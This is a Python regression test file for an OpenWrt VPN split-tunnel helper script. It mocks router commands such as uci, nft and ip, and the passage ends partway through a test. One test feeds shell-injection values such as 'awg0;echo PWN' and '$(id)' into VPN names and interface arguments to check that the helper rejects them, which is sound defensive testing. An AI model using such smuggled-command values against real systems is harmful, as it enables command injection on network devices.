"""Run the actual helper offline with isolated paths and fake router commands.

python3 Tests/helper_regressions.py --work-dir <temporary-directory>
"""
import argparse
import base64
import json
import os
from pathlib import Path
import subprocess
import shutil
import tempfile
import time
import unittest
import zlib
import zoneinfo

MAC = "aa:bb:cc:dd:ee:ff"
ROOT = Path(__file__).resolve().parents[1]
WORK = None
MOCK = r'''#!/usr/bin/env python3
import datetime,fcntl,json,os,re,sys,time,zoneinfo
from pathlib import Path
root=Path(os.environ['FIXTURE_ROOT']); name=Path(sys.argv[0]).name; args=sys.argv[1:]
if name == 'date':
    now=datetime.datetime.fromisoformat(os.environ.get('TEST_NOW','2026-10-23T12:00:00+00:00'))
    if '-r' in args:
        r_idx=args.index('-r')
        target_file=Path(args[r_idx+1]) if r_idx+1<len(args) else None
        if 'TEST_PROBE_MTIME' in os.environ:
            print(os.environ['TEST_PROBE_MTIME'])
        elif target_file and target_file.exists():
            print(int(now.timestamp()))
        else:
            print('0')
        sys.exit(0)
    tz=os.environ.get('TZ') or (root/'TZ').read_text().strip()
    if tz.startswith((':','/')):
        with open(tz.removeprefix(':'),'rb') as f: zone=zoneinfo.ZoneInfo.from_file(f)
    elif tz in ('UTC0','UTC'): zone=datetime.timezone.utc
    elif tz=='MSK-3': zone=datetime.timezone(datetime.timedelta(hours=3))
    else: zone=zoneinfo.ZoneInfo(tz)
    print(now.astimezone(zone).strftime(args[0][1:])); sys.exit(0)
with (root/'commands.jsonl').open('a') as log: log.write(json.dumps([name,args])+'\n')
if name == 'uci':
    args=[x for x in args if x!='-q']; dbfile=root/'uci.json'; db=json.loads(dbfile.read_text())
    def resolve_at(key):
        m=re.fullmatch(r'([A-Za-z0-9_-]+)\.@([A-Za-z0-9_-]+)\[(\d+)\](?:\.(.+))?', key)
        if not m: return key
        config,typ,idx,opt=m.group(1),m.group(2),int(m.group(3)),m.group(4)
        ids=[]; prefix=config+'.'
        for k,v in db.items():
            if not str(k).startswith(prefix): continue
            rest=k[len(prefix):]
            if '.' in rest or v!=typ: continue
            ids.append(rest)
        if idx>=len(ids): return None
        base=prefix+ids[idx]
        return base+'.'+opt if opt else base
    def store_key(key):
        if key in db: return key
        alt=resolve_at(key)
        return alt or key
    if args[0]=='get':
        key=args[1]
        if key not in db:
            alt=resolve_at(key)
            if not alt or alt not in db: sys.exit(1)
            key=alt
        val=db[key]
        if isinstance(val,list): print(' '.join(str(x) for x in val))
        else: print(val)
    elif args[0]=='set':
        key,val=args[1].split('=',1); db[store_key(key)]=val; dbfile.write_text(json.dumps(db))
    elif args[0]=='add':
        config,typ=args[1],args[2]; n=0
        while f'{config}.cfg{n:02d}' in db: n+=1
        sid=f'cfg{n:02d}'; db[f'{config}.{sid}']=typ; dbfile.write_text(json.dumps(db)); print(sid)
    elif args[0]=='commit':
        sys.exit(0)
    elif args[0]=='add_list':
        key,val=args[1].split('=',1)
        cur=db.get(key)
        if isinstance(cur,list): cur.append(val)
        elif cur is not None: db[key]=[cur,val]
        else: db[key]=[val]
        dbfile.write_text(json.dumps(db))
    elif args[0]=='delete':
        key=store_key(args[1])
        if '.' in key and key in db and '.' not in key.split('.',1)[1]:
            for k in [k for k in list(db) if k==key or k.startswith(key+'.')]: db.pop(k,None)
        else:
            db.pop(key,None)
        dbfile.write_text(json.dumps(db))
    elif args[0]=='export': print(json.dumps(db))
    elif args[0]=='show':
        prefix=(args[1]+'.') if len(args)>1 else ''
        for k,v in db.items():
            if not prefix or k.startswith(prefix) or k==args[1]:
                if isinstance(v,list):
                    for item in v: print(f"{k}='{item}'")
                else:
                    print(f"{k}='{v}'")
elif name=='fw4':
    if os.environ.get('FW4_FAIL'):
        sys.stderr.write('fw4 reload failed\n'); sys.exit(1)
    if args and args[0]=='reload':
        nft=root/'nftables'/'34-pilot-dns53.nft'
        (root/'fw4-dns53-present').write_text('1\n' if nft.exists() else '0\n')
    sys.exit(0)
elif name=='ifstatus':
    f=root/'ifstatus.json'
    if f.exists():
        sys.stdout.write(f.read_text())
    elif os.environ.get('TEST_IFSTATUS'):
        print(os.environ['TEST_IFSTATUS'])
    sys.exit(0)
elif name=='ping':
    delay=float(os.environ.get('PING_SLEEP') or 0)
    if delay: time.sleep(delay)
    target=args[-1] if args else ''
    once=set(filter(None, os.environ.get('PING_FAIL_ONCE','').split()))
    if target in once:
        stamp=root/('ping-failed-once-'+target.replace(':','-'))
        if not stamp.exists():
            stamp.write_text('1')
            sys.exit(1)
    ok_targets=set(os.environ.get('PING_OK','').split())
    if target in ok_targets:
        print(f'64 bytes from {target}: seq=0 ttl=56 time=12.3 ms')
        sys.exit(0)
    sys.exit(1)
elif name=='pidof':
    proc=args[-1] if args else ''
    alive=set(os.environ.get('PIDOF_ALIVE','crond').split())
    if proc=='crond' and (root/'crond-restarted').exists():
        sys.exit(0)
    if proc=='dnsmasq' and not os.environ.get('DNSMASQ_DEAD') and ('dnsmasq' in alive or (root/'dnsmasq-restarted').exists()):
        sys.exit(0)
    sys.exit(0 if proc in alive else 1)
elif name=='dnsmasq':
    if '--version' in args:
        if os.environ.get('DNSMASQ_NO_NFTSET'):
            print('Dnsmasq version 2.90')
            print('Compile time options: IPv6 GNU-getopt no-DBus UBus no-ipset no-nftset')
        else:
            print('Dnsmasq version 2.90')
            print('Compile time options: IPv6 GNU-getopt no-DBus UBus no-ipset nftset')
        sys.exit(0)
    if '--test' in args:
        if os.environ.get('DNSMASQ_TEST_FAIL'):
            sys.stderr.write('dnsmasq: mock syntax check failed\n')
            sys.exit(1)
        dnsmasq_dir=root/'dnsmasq.d'
        if dnsmasq_dir.exists():
            for cf in dnsmasq_dir.glob('*.conf'):
                for line in cf.read_text().splitlines():
                    if len(line)>=1024:
                        sys.stderr.write(f'dnsmasq: bad option at {cf.name} (line >= 1024 bytes)\n')
                        sys.exit(1)
    sys.exit(0)
elif name=='ps':
    if os.environ.get('PS_OUTPUT'):
        print(os.environ['PS_OUTPUT'])
    elif 'crond' in set(os.environ.get('PIDOF_ALIVE','crond').split()) or (root/'crond-restarted').exists():
        print('100 root crond -f')
    sys.exit(0)
elif name=='flock':
    op = 0
    fd = None
    nonblock = False
    for a in args:
        if a.startswith('-'):
            for ch in a[1:]:
                if ch == 'x': op = fcntl.LOCK_EX
                elif ch == 's': op = fcntl.LOCK_SH
                elif ch == 'u': op = fcntl.LOCK_UN
                elif ch == 'n': nonblock = True
        else:
            try: fd = int(a)
            except ValueError: pass
    if fd is None: sys.exit(1)
    if nonblock and op in (fcntl.LOCK_EX, fcntl.LOCK_SH): op |= fcntl.LOCK_NB
    try:
        fcntl.flock(fd, op)
        sys.exit(0)
    except OSError:
        sys.exit(1)
elif name=='conntrack':
    ct_file = root / 'conntrack.txt'
    if os.environ.get('PILOT_CONNTRACK_FAIL'):
        sys.exit(1)
    if ct_file.exists():
        sys.stdout.write(ct_file.read_text())
        sys.exit(0)
    sys.exit(1)
elif name=='nft':
    if os.environ.get('PILOT_PREFIX_NFT'):
        st_path = root / 'nft_prefix_state.json'
        def load_px():
            if st_path.exists():
                return json.loads(st_path.read_text())
            return {'table': True, 'chains': {}, 'sets': {'direct4': [], 'vpn4': []}, 'next_handle': 1}
        def save_px(st):
            st_path.write_text(json.dumps(st))
        st = load_px()
        if args[:4]==['list','table','inet','fw4'] or args[:5]==['-a','list','table','inet','fw4']:
            annotated = args[0]=='-a'
            print('table inet fw4 {')
            for sname, elems in st.get('sets', {}).items():
                body = ', '.join(elems)
                print(f'    set {sname} {{')
                if body:
                    print(f'        elements = {{ {body} }}')
                print('    }')
            for cname, chain in st.get('chains', {}).items():
                print(f'    chain {cname} {{')
                for rule in chain.get('rules', []):
                    extra = f' # handle {rule["handle"]}' if annotated else ''
                    print(f'        {rule["text"]}{extra}')
                print('    }')
            print('}')
            sys.exit(0)
        if args[:4]==['list','chain','inet','fw4'] and len(args)>=5:
            cname = args[4]
            chain = st.get('chains', {}).get(cname)
            if not chain:
                sys.exit(1)
            print('table inet fw4 {')
            print(f'    chain {cname} {{')
            for rule in chain.get('rules', []):
                print(f'        {rule["text"]}')
            print('    }')
            print('}')
            sys.exit(0)
        if args[:4]==['list','set','inet','fw4'] and len(args)>=5:
            sname = args[4]
            if sname not in st.get('sets', {}):
                sys.exit(1)
            elems = ', '.join(st['sets'][sname])
            print(f'table inet fw4 {{ set {sname} {{ elements = {{ {elems} }} }} }}')
            sys.exit(0)
        if args[:2]==['get','element'] and len(args)>=6 and args[2:4]==['inet','fw4']:
            sname = args[4]
            elem = args[5].strip('{} ').strip()
            if elem in st.get('sets', {}).get(sname, []):
                sys.exit(0)
            sys.exit(1)
        if args[:2]==['add','table'] and len(args)>=4 and args[3]=='fw4':
            st['table'] = True
            save_px(st)
            sys.exit(0)
        if args[:2]==['add','set'] and len(args)>=5 and args[2:4]==['inet','fw4']:
            st.setdefault('sets', {}).setdefault(args[4], [])
            save_px(st)
            sys.exit(0)
        if args[:2]==['flush','set'] and len(args)>=5 and args[2:4]==['inet','fw4']:
            st.setdefault('sets', {})[args[4]] = []
            save_px(st)
            sys.exit(0)
        if args[:2]==['delete','set'] and len(args)>=5 and args[2:4]==['inet','fw4']:
            st.get('sets', {}).pop(args[4], None)
            save_px(st)
            sys.exit(0)
        if args[:2]==['add','chain'] and len(args)>=5 and args[2:4]==['inet','fw4']:
            st.setdefault('chains', {}).setdefault(args[4], {'rules': []})
            save_px(st)
            sys.exit(0)
        if args[:2]==['add','rule'] and len(args)>=5 and args[2:4]==['inet','fw4']:
            cname = args[4]
            text = ' '.join(args[5:])
            chain = st.setdefault('chains', {}).setdefault(cname, {'rules': []})
            handle = int(st.get('next_handle', 1))
            st['next_handle'] = handle + 1
            chain.setdefault('rules', []).append({'text': text, 'handle': handle})
            save_px(st)
            sys.exit(0)
        if args[:2]==['delete','rule'] and 'handle' in args and len(args)>=5:
            cname = args[4]
            handle = int(args[args.index('handle')+1])
            chain = st.get('chains', {}).get(cname)
            if chain:
                chain['rules'] = [r for r in chain.get('rules', []) if r.get('handle') != handle]
            save_px(st)
            sys.exit(0)
        if args and args[0]=='-f' and len(args)>=2 and args[1] != '-':
            body = Path(args[1]).read_text()
            for line in body.splitlines():
                line=line.strip()
                if not line.startswith('add element'):
                    continue
                parts=line.split(None, 5)
                if len(parts) < 6:
                    continue
                sname=parts[4]
                blob=parts[5].strip()
                if blob.startswith('{'):
                    blob=blob[1:]
                if blob.endswith('}'):
                    blob=blob[:-1]
                elems=[e.strip() for e in blob.split(',') if e.strip()]
                cur=st.setdefault('sets', {}).setdefault(sname, [])
                for elem in elems:
                    if elem not in cur:
                        cur.append(elem)
            save_px(st)
            sys.exit(0)
    if args[:4]==['list','table','inet','fw4']:
        fw4 = root / 'nft_fw4.txt'
        if fw4.exists():
            sys.stdout.write(fw4.read_text())
        sys.exit(0)
    if args[:2]==['get','element'] and len(args) >= 6 and args[2:4]==['inet','fw4']:
        blob = (root / 'nft_elements.txt').read_text() if (root / 'nft_elements.txt').exists() else ''
        set_name = args[4]
        elem = args[5].strip('{} ').strip()
        for line in blob.splitlines():
            parts = line.split(None, 1)
            if len(parts) == 2 and parts[0] == set_name and parts[1] == elem:
                sys.exit(0)
        sys.exit(1)
    if args[:2]==['list','flowtables']:
        ft_file = root / 'nft_flowtables.txt'
        if os.environ.get('PILOT_NFT_FLOWTABLES'):
            print(os.environ['PILOT_NFT_FLOWTABLES'])
        elif ft_file.exists():
            sys.stdout.write(ft_file.read_text())
        sys.exit(0)
    if os.environ.get('PILOT_NFT_STATEFUL'):
        st_file = root / 'nft_pilot_usage.json'
        def load_st():
            if st_file.exists(): return json.loads(st_file.read_text())
            return {'exists': False, 'chains': {}, 'rules': {}}
        def save_st(st): st_file.write_text(json.dumps(st))
        st = load_st()
        if args[:4]==['list','table','netdev','pilot_usage']:
            if not st['exists']: sys.exit(1)
            print('table netdev pilot_usage {')
            for cname, spec in st['chains'].items():
                print(f'\tchain {cname} {{')
                print(f'\t\t{spec}')
                for rl in st['rules'].get(cname, []):
                    print(f'\t\t{rl}')
                print('\t}')
            print('}')
            sys.exit(0)
        if args[:2]==['delete','table'] and len(args)>=4 and args[3]=='pilot_usage':
            save_st({'exists': False, 'chains': {}, 'rules': {}})
            sys.exit(0)
        if args[:2]==['add','table'] and len(args)>=4 and args[3]=='pilot_usage':
            st['exists'] = True; save_st(st); sys.exit(0)
        if args[:2]==['add','chain'] and len(args)>=5 and args[3]=='pilot_usage':
            cname = args[4]
            spec = ' '.join(args[5:])
            if 'egress' in spec and os.environ.get('MOCK_EGRESS_FAIL'):
                sys.stderr.write('Error: Could not process rule: Operation not supported\n')
                sys.exit(1)
            st['exists'] = True
            st['chains'][cname] = spec
            st['rules'].setdefault(cname, [])
            save_st(st)
            sys.exit(0)
        if args[:2]==['add','rule'] and len(args)>=5 and args[3]=='pilot_usage':
            cname = args[4]
            st['rules'].setdefault(cname, []).append(' '.join(args[5:]))
            save_st(st)
            sys.exit(0)
    if os.environ.get('TEST_FULL'):
        chain=root/'full-chain'
        if args[:4]==['list','chain','inet','fw4']:
            sys.exit(0 if chain.exists() else 1)
        if args[0]=='-f':
            body=sys.stdin.read() if args[1]=='-' else Path(args[1]).read_text()
            if os.environ.get('NFT_FAIL'):
                print('mock nft: rejected transaction',file=sys.stderr); sys.exit(1)
            if 'delete chain' in body: chain.unlink(missing_ok=True)
            else: chain.write_text(body)
            sys.exit(0)
    if args[:5]==['list','chain','netdev','pilot_ctl','up']:
        print('ether saddr aa:bb:cc:dd:ee:ff counter packets 1 bytes '+os.environ.get('NET_BYTES','0')+' comment "use"')
    if args[:4]==['list','table','netdev','pilot_usage']:
        if not os.environ.get('USAGE_TABLE'): sys.exit(1)
        print('table netdev pilot_usage {\n\tchain up {\n\t\t' + os.environ.get('USAGE_NFT_UP', 'ether saddr 11:22:33:44:55:66 counter packets 1 bytes 5000 comment "vol"') + '\n\t}\n\tchain down {\n\t\t' + os.environ.get('USAGE_NFT_DN', 'ether daddr 11:22:33:44:55:66 counter packets 1 bytes 3000 comment "vol"') + '\n\t}\n}')
        sys.exit(0)
    if args[:5]==['list','chain','netdev','pilot_usage','up']:
        print(os.environ.get('USAGE_NFT_UP', 'ether saddr 11:22:33:44:55:66 counter packets 1 bytes 5000 comment "vol"'))
        sys.exit(0)
    if args[:5]==['list','chain','netdev','pilot_usage','down']:
        print(os.environ.get('USAGE_NFT_DN', 'ether daddr 11:22:33:44:55:66 counter packets 1 bytes 3000 comment "vol"'))
        sys.exit(0)
    if args[:2]==['add','table'] and len(args)>=4 and args[3]=='pilot_usage':
        os.environ['USAGE_TABLE']='1'; sys.exit(0)
    if args[:2]==['add','chain'] and 'pilot_usage' in args:
        sys.exit(0)
    if args[:2]==['add','rule'] and 'pilot_usage' in args:
        sys.exit(0)
    if args==['-f','-']: sys.stdin.read()
elif name=='ifup':
    if os.environ.get('IFUP_FAIL'):
        sys.stderr.write('ifup failed\\n'); sys.exit(1)
    iface=args[0] if args else ''
    if iface: (root/'sys-net'/iface).mkdir(parents=True, exist_ok=True)
    sys.exit(0)
elif name=='ifdown':
    if os.environ.get('IFDOWN_FAIL'):
        sys.stderr.write('ifdown failed\\n'); sys.exit(1)
    iface=args[0] if args else ''
    sys.exit(0)
elif name=='ip':
    if 'get' in args:
        dev = os.environ.get('IP_ROUTE_GET_DEV', 'eth0')
        print(f"{args[-1]} dev {dev} src 192.168.1.100")
        sys.exit(0)
    if 'route' in args and 'show' in args:
        if os.environ.get('NO_DEFAULT_ROUTE') or (root/'no_default_route').exists():
            sys.exit(0)
        route_file=root/'ip_route.txt'
        if route_file.exists():
            sys.stdout.write(route_file.read_text()); sys.exit(0)
        if os.environ.get('IP_ROUTE_OUTPUT'):
            sys.stdout.write(os.environ['IP_ROUTE_OUTPUT']); sys.exit(0)
        print('default via 192.0.2.254 dev wan'); sys.exit(0)
    if args[:2]==['rule','add']:
        if os.environ.get('IP_RULE_FAIL'):
            sys.stderr.write('ip rule refused\\n'); sys.exit(1)
        if os.environ.get('IP_RULE_EXISTS'):
            sys.stderr.write('RTNETLINK answers: File exists\\n'); sys.exit(1)
        rules=root/'ip-rules'
        rules.write_text((rules.read_text() if rules.exists() else '')+' '.join(args)+'\\n')
        sys.exit(0)
    if args[:2]==['rule','show']:
        text=(root/'ip-rules').read_text() if (root/'ip-rules').exists() else ''
        for line in text.splitlines():
            parts=line.split()
            if 'from' in parts:
                addr=parts[parts.index('from')+1]
                if os.environ.get('RULE_BARE') and addr.endswith('/32'): addr=addr[:-3]
                print('from %s lookup 200'%addr)
        sys.exit(0)
    if 'addr' in args:
        addr_f=root/'ip-addr'
        if addr_f.exists(): sys.stdout.write(addr_f.read_text())
        sys.exit(0)
    if 'neigh' in args:
        if '-6' in args and (root/'ip-6-neigh').exists():
            sys.stdout.write((root/'ip-6-neigh').read_text())
        else:
            neigh=root/'ip-neigh'
            if neigh.exists(): sys.stdout.write(neigh.read_text())
        sys.exit(0)
    if args[:2]==['rule','del']:
        if 'fwmark' in args or ('priority' in args and 'from' not in args):
            rules_f=root/'ip-rules'
            lines=rules_f.read_text().splitlines() if rules_f.exists() else []
            key = args[args.index('fwmark')+1] if 'fwmark' in args else args[args.index('priority')+1]
            idx = next((i for i, l in enumerate(lines) if key in l.split()), None)
            if idx is None:
                sys.exit(2)
            del lines[idx]
            rules_f.write_text('\n'.join(lines)+('\n' if lines else ''))
        sys.exit(0)
    if args[:2] in (['route','flush'],['route','replace']):
        fail_sub=os.environ.get('IP_ROUTE_REPLACE_FAIL','')
        if fail_sub and args[:2]==['route','replace'] and fail_sub in ' '.join(args):
            sys.stderr.write('ip route replace failed\n')
            sys.exit(1)
        sys.exit(0)
elif name=='sysupgrade':
    if '-b' in args:
        idx=args.index('-b')
        tar_path=Path(args[idx+1])
        mode=tar_path.stat().st_mode & 0o777
        (root/'backup_mode.txt').write_text(oct(mode))
        tar_path.write_bytes(b'dummy-backup-archive-content')
        sys.exit(0)
elif name=='iwinfo':
    if 'phyname' in args:
        print('phy0')
        sys.exit(0)
    if 'freqlist' in args:
        fixture=root/'iwinfo_freqlist.txt'
        if fixture.exists():
            sys.stdout.write(fixture.read_text())
        else:
            print('* 2412 MHz [Channel 1]\n  2437 MHz [Channel 6]\n  5180 MHz [Channel 36]\n  5200 MHz [Channel 40]\n  5260 MHz [Channel 52] (radar detection)\n  5745 MHz [Channel 149]')
        sys.exit(0)
    if 'htmodelist' in args:
        print('HT20 HT40 VHT20 VHT40 VHT80 VHT160 HE20 HE40 HE80 HE160')
        sys.exit(0)
    if 'info' in args:
        fixture=root/'iwinfo_info.txt'
        if fixture.exists():
            sys.stdout.write(fixture.read_text())
        else:
            print('phy0-ap0  ESSID: "Home"\n          Mode: Master  Channel: 36 (5.180 GHz)\n          Tx-Power: 20 dBm  Link Quality: 70/70\n          Signal: -40 dBm  Noise: -95 dBm\n          HW Mode(s): 802.11ax/ac/n')
        sys.exit(0)
    if 'txpower' in args:
        print('20 dBm')
        sys.exit(0)
elif name=='iw':
    if 'station' in args and 'dump' in args:
        sta_file = root / 'iw_station_dump.txt'
        if sta_file.exists():
            sys.stdout.write(sta_file.read_text())
        else:
            print("Station aa:bb:cc:dd:ee:ff (on phy0-ap0)\n\trx bytes: 1000\n\ttx bytes: 2000")
    elif 'survey' in args and 'dump' in args:
        print("frequency: 5180 MHz [in use]\nnoise: -95 dBm\nchannel active time: 1000 ms\nchannel busy time: 100 ms\nchannel receive time: 50 ms\nchannel transmit time: 50 ms")
    elif 'info' in args:
        managed = set(os.environ.get('IW_MANAGED_IF', '').split())
        if len(args) >= 2 and args[1] in managed:
            print("\ttype managed\n\tchannel 36 (5180 MHz), width: 20 MHz, center1: 5180 MHz")
        else:
            print("\tchannel 36 (5180 MHz), width: 20 MHz, center1: 5180 MHz")
    elif 'phy' in args and 'channels' in args:
        print("* 5180 MHz [36] (20.0 dBm)\n  Maximum TX power: 20.0 dBm\n  Channel widths: 20MHz 40MHz 80MHz 160MHz")
    elif 'reg' in args and 'get' in args:
        print("global\ncountry RU: DFS-UNSET")
    elif 'scan' in args and 'dump' in args:
        print("BSS 00:11:22:33:44:55(on phy0-ap0)\n\tfreq: 5180\n\tsignal: -60 dBm\n\tlast seen: 120 ms ago\n\tSSID: NeighborWiFi\n\t* primary channel: 36")
    sys.exit(0)
elif name=='brctl':
    if 'showmacs' in args:
        fdb = root / 'brctl_showmacs.txt'
        if fdb.exists():
            sys.stdout.write(fdb.read_text())
    sys.exit(0)
elif name=='bridge':
    if 'fdb' in args:
        fdb = root / 'bridge_fdb.txt'
        if fdb.exists():
            sys.stdout.write(fdb.read_text())
    sys.exit(0)
'''


class HelperTests(unittest.TestCase):
    def setUp(self):
        if WORK: os.makedirs(WORK, exist_ok=True)
        self.temp = tempfile.TemporaryDirectory(dir=WORK)
        self.root = Path(self.temp.name)
        self.router = self.root/'vpnsplit'
        (self.router/'secrets').mkdir(parents=True)
        self.bin = self.root/'bin'; self.bin.mkdir()
        for name in ('uci','nft','ip','ifup','ifdown','sleep','awg','wg','logger','date','sysupgrade','ifstatus','ping','pidof','ps','iw','fw4','iwinfo','dnsmasq','brctl','bridge','flock','conntrack'):
            path=self.bin/name; path.write_text(MOCK); path.chmod(0o755)
        (self.root/'TZ').write_text('UTC0\n')
        (self.root/'uci.json').write_text('{}')
        (self.root/'proc').mkdir(parents=True, exist_ok=True)
        (self.root/'proc'/'uptime').write_text('1000.00 2000.00\n')
        (self.root/'dnsmasq.d').mkdir(parents=True, exist_ok=True)
        (self.root/'config').mkdir(parents=True, exist_ok=True)
        (self.root/'sys-net').mkdir(parents=True, exist_ok=True)
        (self.root/'sys-net'/'phy0-ap0').mkdir(parents=True, exist_ok=True)
        (self.root/'backups').mkdir(parents=True, exist_ok=True)
        rc_common = self.root/'rc.common'
        rc_common.write_text(
            f'#!/bin/sh\n'
            f'svc="$(basename "$1")"\n'
            f'act="$2"\n'
            f'echo "[\\"rc.common\\", [\\"$svc\\", \\"$act\\"]]" >> "{self.root}/commands.jsonl"\n'
            f'case "$act" in\n'
            f'  enable) touch "{self.root}/$svc-enabled" ;;\n'
            f'  disable) rm -f "{self.root}/$svc-enabled" ;;\n'
            f'  enabled) [ -f "{self.root}/$svc-enabled" ] ;;\n'
            f'  start|restart|reload) touch "{self.root}/$svc-started" ;;\n'
            f'  stop) rm -f "{self.root}/$svc-started" ;;\n'
            f'esac\n'
        )
        rc_common.chmod(0o755)
        self.routes=self.router/'tunnel-routes.sh'
        self.routes.write_text("#!/bin/sh\nPRIMARY_EP=192.0.2.10\nBACKUP_EP=192.0.2.11\n")
        self.routes.chmod(0o755)
        services=self.root/'services'; services.mkdir()
        for name in ('cron','system','dnsmasq','network'):
            p=services/name
            if name == 'cron':
                p.write_text(f'#!/bin/sh\ntouch "{self.root / "crond-restarted"}"\nexit 0\n')
            elif name == 'dnsmasq':
                p.write_text(
                    f'#!/bin/sh\n'
                    f'[ -n "$DNSMASQ_RESTART_FAIL" ] && exit 1\n'
                    f'[ -n "$DNSMASQ_DEAD" ] || touch "{self.root / "dnsmasq-restarted"}"\n'
                    f'exit 0\n'
                )
            else:
                p.write_text('#!/bin/sh\nexit 0\n')
            p.chmod(0o755)
        source=(ROOT/'Sources/RouterPilotKit/Model/RouterHelperScript.swift').read_text()
        helper=source.split('static let text = #"""\n',1)[1].rsplit('\n"""#',1)[0]
        replacements={'/etc/vpnsplit':str(self.router),'/root/pilot-backups':str(self.root/'backups'),
                      '/opt/zapret2':str(self.root/'zapret'),'/etc/nftables.d':str(self.root/'nftables'),
                      '/usr/share/nftables.d':str(self.root/'nftshare'),'/etc/crontabs/root':str(self.root/'cron'),
                      '/etc/init.d':str(services),'/etc/rc.common':str(rc_common),
                      '/etc/TZ':str(self.root/'TZ'),'/tmp/TZ':str(self.root/'TZ'),
                      '/tmp/pilot':str(self.root/'pilot'),'/tmp/vpnsplit.active':str(self.root/'active'),
                      '/tmp/vpnsplit.dns-mode':str(self.root/'dns-mode'),
                      '/sys/class/net':str(self.root/'sys-net'),'/etc/hotplug.d':str(self.root/'hotplug'),
                      '/etc/dnsmasq.d':str(self.root/'dnsmasq.d'),'/etc/config':str(self.root/'config'),
                      '/proc/uptime':str(self.root/'proc'/'uptime'),'/etc/xray':str(self.root/'xray'),
                      '/etc/sysupgrade.conf':str(self.root/'sysupgrade.conf')}
        for before,after in replacements.items(): helper=helper.replace(before,after)
        self.helper=self.root/'helper.sh'; self.helper.write_text(helper)
        self.env=dict(os.environ,PATH=str(self.bin)+os.pathsep+os.environ['PATH'],FIXTURE_ROOT=str(self.root))
        syntax=subprocess.run(['/bin/sh','-n',str(self.helper)],capture_output=True,text=True)
        self.assertEqual(syntax.returncode,0,syntax.stderr)

    def tearDown(self): self.temp.cleanup()

    def run_helper(self,*args,stdin='',ok=True):
        result=subprocess.run(['/bin/sh',str(self.helper),*args],input=stdin,capture_output=True,text=True,env=self.env,timeout=15)
        if ok: self.assertEqual(result.returncode,0,result.stderr+result.stdout)
        else: self.assertNotEqual(result.returncode,0,result.stdout)
        return result

    def setup_full(self):
        self.env['TEST_FULL']='1'
        (self.root/'nftables').mkdir()
        (self.root/'active').write_text('awg0\n')
        return self.root/'nftables'/'36-pilot-fullvpn.nft'

    def test_full_rejected_transaction_does_not_change_policy_or_pin(self):
        config=self.setup_full()
        (self.router/'force').write_text('direct\n')
        self.env['NFT_FAIL']='1'
        result=self.run_helper('set-mode','full',ok=False)
        self.assertIn('rejected transaction',result.stderr)
        self.assertNotIn('mode=full',result.stdout)
        self.assertFalse(config.exists())
        self.assertEqual((self.router/'force').read_text(),'direct\n')

    def test_set_mode_pins_discovered_vpn_not_only_awg0(self):
        self.env['TEST_FULL'] = '1'
        self.env['PS_OUTPUT'] = '/bin/sh /etc/vpnsplit/failover.sh\n'
        (self.root/'nftables').mkdir(exist_ok=True)
        (self.root/'sys-net'/'wg0').mkdir(parents=True)
        (self.root/'active').write_text('wg0\n')
        result = self.run_helper('set-mode', 'wg0')
        self.assertIn('mode=wg0\n', result.stdout)
        self.assertIn('state=wg0\n', result.stdout)
        self.assertEqual((self.router/'force').read_text().strip(), 'wg0')

    def test_set_mode_rejects_unknown_vpn_name(self):
        result = self.run_helper('set-mode', 'awg0;echo', ok=False)
        self.assertNotIn('mode=', result.stdout)
        self.assertFalse((self.router/'force').exists())

    def test_awg_sysfs_interfaces_survive_empty_uci(self):
        (self.root/'uci.json').write_text('{}')
        (self.root/'active').write_text('')
        for name in ('awg0', 'awg1'):
            (self.root/'sys-net'/name).mkdir(parents=True)
        out = self.run_helper('health').stdout
        self.assertIn('vpns=awg0 awg1\n', out)
        self.assertNotIn('vpns_missing=1', out)
        self.assertIn('awg0_present=1\n', out)
        self.assertIn('awg1_present=1\n', out)

    def test_empty_vpn_list_is_explicit(self):
        (self.root/'uci.json').write_text('{}')
        (self.root/'active').write_text('')
        out = self.run_helper('health').stdout
        self.assertIn('vpns=\n', out)
        self.assertIn('vpns_missing=1\n', out)

    def test_shell_metacharacters_in_vpn_names_are_skipped(self):
        bad_names = ['awg0;echo PWN', '$(id)', 'awg0)', 'awg 0']
        for name in bad_names:
            with self.subTest(name=name):
                (self.root/'active').write_text(name + '\n')
                (self.router/'force').write_text(name + '\n')
                uci_name = name if ' ' not in name else 'awg0;echo PWN'
                (self.root/'uci.json').write_text(json.dumps({
                    f'network.{uci_name}.proto': 'amneziawg'
                }))
                marker = self.root / 'pwn'
                marker.unlink(missing_ok=True)
                result = self.run_helper('health')
                self.assertNotIn('PWN', result.stdout)
                self.assertNotIn('PWN', result.stderr)
                vpns = next(line for line in result.stdout.splitlines() if line.startswith('vpns='))
                self.assertEqual(vpns, 'vpns=')
                self.assertFalse(marker.exists())
                logged = self.logged_commands('logger')
                self.assertTrue(any('skip invalid vpn name' in ' '.join(args) for args in logged), logged)
                (self.root/'commands.jsonl').unlink(missing_ok=True)
        for via in ['wan;echo PWN', '$(echo PWN)', 'wan)', 'wa n']:
            with self.subTest(via=via):
                result = self.run_helper('diag', 'ping', '127.0.0.1', via, ok=False)
                self.assertIn('bad interface', result.stderr)
                self.assertNotIn('PWN', result.stdout)
                self.assertNotIn('PWN', result.stderr)
                pings = self.logged_commands('ping')
                self.assertEqual(pings, [])

    def test_full_without_vpns_fails_before_changing_policy(self):
        config=self.setup_full()
        (self.root/'active').write_text('')
        (self.router/'force').write_text('direct\n')
        result=self.run_helper('set-mode','full',ok=False)
        self.assertIn('VPN нет', result.stderr)
        self.assertNotIn('mode=full', result.stdout)
        self.assertFalse(config.exists())
        self.assertFalse((self.root/'full-chain').exists())
        self.assertEqual((self.router/'force').read_text(), 'direct\n')
        self.assertEqual((self.root/'active').read_text(), '')

    def test_full_applies_rules_and_confirms_mode(self):
        config=self.setup_full()
        result=self.run_helper('set-mode','full')
        self.assertIn('mode=full',result.stdout)
        self.assertIn('state=awg0',result.stdout)
        self.assertTrue(config.exists())
        body=(self.root/'full-chain').read_text()
        self.assertIn('meta mark set 0x0',body)
        self.assertNotIn('@direct4',body)
        self.assertIn('143, 465, 587, 993, 995',body)
        saved=config.read_text()
        self.assertNotIn('@direct4',saved)
        self.run_helper('set-mode','auto')
        self.assertFalse(config.exists())
        self.assertFalse((self.root/'full-chain').exists())

    def test_failed_full_removal_preserves_config_and_pin(self):
        config=self.setup_full()
        self.run_helper('set-mode','full')
        self.env['NFT_FAIL']='1'
        self.run_helper('set-mode','direct',ok=False)
        self.assertTrue(config.exists())
        self.assertTrue((self.root/'full-chain').exists())
        self.assertFalse((self.router/'force').exists())

    def test_full_mode_preserves_usable_dns_when_no_global_dns(self):
        # 1. When dns.conf and vpn configs have no DNS, verify fallback to wan_dns.
        self.setup_full()
